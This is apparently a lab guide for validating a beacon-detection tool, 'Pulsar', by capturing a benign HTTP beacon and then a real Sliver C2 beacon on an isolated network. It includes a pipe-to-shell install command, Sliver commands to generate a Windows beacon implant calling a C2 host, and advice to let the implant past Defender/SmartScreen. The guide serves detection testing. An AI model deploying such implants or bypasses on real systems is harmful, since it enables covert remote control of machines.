# Pulsar Lab — Producing Real Beacon Captures

Two ways to put genuine beacon traffic on the wire and feed it to `pulsar detect`,
in increasing order of realism. Do them in sequence: Phase A proves your capture
workflow with zero risk, Phase B adds a real C2 framework.

## Safety & isolation (read first)

- Run everything on an **isolated homelab network with no route** to production, the
  internet, or (especially) the CUI/SDC enclave. In Proxmox, put the lab VMs on a
  dedicated bridge (e.g. `vmbr-lab`) with no uplink.
- **Snapshot** each VM before running an implant; **roll back / tear down** after.
- Point beacons **only at infrastructure you own in this lab**. Never at anything else.
- Phase A is benign (a periodic HTTP client). Phase B runs a real C2 framework, so
  keep it fully contained.

## Sequence overview

```
Phase A  benign HTTP beacon  ->  tcpdump  ->  pulsar detect   (validate the workflow)
Phase B  Sliver HTTP beacon  ->  tcpdump  ->  pulsar detect   (validate on real C2)
```

Both give you **ground truth**: you choose the sleep and jitter, so you can compare
Pulsar's recovered period against what you configured.

---

## Phase A — Benign beacon simulator

`beacon_sim.py` issues periodic HTTP GETs to a listener you control. No C2, no
tasking — just capturable timing.

### Quickest (single host, loopback capture)

```bash
# terminal 1: the listener you control
python3 -m http.server 8080

# terminal 2: capture loopback traffic to the listener
sudo tcpdump -i lo -w phaseA.pcap 'tcp port 8080'

# terminal 3: the beacon timing generator (60s +/-30%, ~40 check-ins)
python3 beacon_sim.py --url http://127.0.0.1:8080/ --period 60 --jitter 0.3 --count 40
```

For a fast dry run, use `--period 3 --count 30` so it finishes in a couple of minutes.

### More realistic (two VMs)

Put a **listener VM** (runs `python3 -m http.server 8080` + `tcpdump`) and a
**workstation VM** (runs `beacon_sim.py --url http://<listener-ip>:8080/`) on the
isolated bridge. Capture on the listener's interface:

```bash
sudo tcpdump -i eth0 -w phaseA.pcap 'host <workstation-ip> and tcp port 8080'
```

### Detect

```bash
pulsar detect phaseA.pcap --min-events 8
```

Expected: the workstation->listener conversation is flagged as a beacon, with a
recovered period near your configured 60s.

---

## Phase B — Sliver C2

[Sliver](https://github.com/BishopFox/sliver) is an open-source C2 framework. In
**beacon mode** the implant checks in asynchronously on a jittered timer — exactly
the behavior Pulsar targets.

### 1. Build the isolated segment

Two VMs on `vmbr-lab`:
- **c2** (Linux, e.g. Ubuntu): Sliver server + tcpdump (+ Pulsar).
- **target** (Windows 10/11 or Linux): runs the generated beacon. Snapshot it first.

### 2. Install Sliver on the c2 VM

```bash
curl https://sliver.sh/install | sudo bash     # installs server + client
sliver                                          # drop into the Sliver console
```

### 3. Generate an HTTP beacon (known sleep + jitter)

In the Sliver console — `--http` keeps the traffic easy to capture, `--seconds` sets
the base interval, and `--jitter` adds up to that many **seconds** of random delay
(so `--seconds 30 --jitter 30` checks in every 30-60s):

```
sliver > generate beacon --http <c2-ip> --seconds 30 --jitter 30 --os windows --save /tmp
sliver > http                                   # start the HTTP listener
```

### 4. Deliver and run on the target

Host the implant from the c2 VM (`python3 -m http.server 8000` in `/tmp`), download it
on the target, and run it. On a lab Windows target you may need to allow it past
Defender/SmartScreen — that's lab configuration, and fine on a disposable, isolated VM.
Confirm the check-ins:

```
sliver > beacons            # watch the Last/Next check-in columns move with jitter
```

### 5. Capture and detect

On the c2 VM, capture the beacon's HTTP traffic and let it run for enough cycles
(with a 30s interval, ~45 minutes gives ~60-90 check-ins):

```bash
sudo tcpdump -i eth0 -w phaseB.pcap 'host <target-ip> and tcp port 80'
# ...wait for cycles, then Ctrl-C...
pulsar detect phaseB.pcap --min-events 8 --session-gap 5
```

Expected: the target->c2 conversation is flagged, with a recovered period near your
configured interval. Because Sliver's jitter is additive, the recovered period will
sit a little above `--seconds` (around interval + half the jitter).

---

## Why this validates Pulsar

In both phases you set the rhythm, so the recovered period and false-alarm probability
can be checked against known ground truth. Phase B specifically demonstrates detection
of a real framework's jittered beacon — the strongest evidence for the writeup and the
most compelling moment for the demo video.
